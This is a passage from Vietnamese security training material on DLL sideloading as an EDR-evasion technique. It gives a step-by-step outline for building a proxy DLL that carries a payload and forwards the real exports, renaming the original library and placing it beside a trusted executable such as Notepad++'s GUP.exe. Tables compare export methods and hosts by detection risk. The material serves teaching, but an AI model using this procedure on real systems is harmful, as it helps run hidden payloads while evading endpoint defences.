│  PHASE 3: WEAPONIZATION                                                 │
│  ┌──────────────────────────────────────────────────────────┐           │
│  │ 9. Code DLL:                                             │           │
│  │    • Export target function (đặt payload + proxy)        │           │
│  │    • Forward các hàm khác bằng #pragma comment(linker)   │           │
│  │    • Dùng CreateThread cho payload (tránh Loader Lock)   │           │
│  │    • DllMain để trống                                    │           │
│  │ 10. Nếu cần ordinal → tạo .def file                     │           │
│  └────────────────────────┬─────────────────────────────────┘           │
│                           ▼                                             │
│  PHASE 4: DEPLOYMENT                                                    │
│  ┌──────────────────────────────────────────────────────────┐           │
│  │ 11. Rename DLL gốc (ví dụ: libcurl.dll → gup.dll)       │           │
│  │ 12. Compile custom DLL, đặt tên DLL gốc                 │           │
│  │ 13. Đặt tất cả vào cùng thư mục                         │           │
│  │ 14. Chạy exe → Payload executes + App runs normally     │           │
│  └──────────────────────────────────────────────────────────┘           │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## Bảng So Sánh: 3 Phương Pháp Export

| Phương pháp | Khi nào dùng | Ưu điểm | Nhược điểm |
|---|---|---|---|
| **`__declspec(dllexport)`** | Export bằng tên hàm | Đơn giản, trực quan | Không control ordinal |
| **`#pragma comment(linker, "/export:...")`** | Forward hàm đến DLL khác | Proxy forwarding tự động | Không dùng cho target function |
| **Module Definition File (.def)** | Export bằng ordinal number cụ thể | Control chính xác ordinal | Cần tạo file thêm |

---

## Bảng So Sánh: 2 Ví dụ trong tài liệu

| Tiêu chí | msdtc.exe (Section 3.1) | GUP.exe / OpenHardwareMonitor (Section 3.2-3.3) |
|---|---|---|
| **Loại app** | System binary (Microsoft) | Third-party (Notepad++ / Open-source) |
| **Rủi ro EDR** | Cao (chạy ngoài System32 → bất thường) | Thấp (third-party app chạy ở đâu cũng hợp lý) |
| **DLL target** | msdtctm.dll | libcurl.dll / DWrite.dll |
| **Import method** | Ordinal (cần .def file) | Name (dùng __declspec) |
| **Có cần Proxy?** | Không (demo đơn giản) | Có (cần app chạy bình thường) |
| **Loader Lock?** | Thử cả hai cách | Dùng CreateThread |

---

*CCD-B Training Program — Module 05: Basic Evasion Strategies for EDR — Chapter 3: DLL Sideloading*
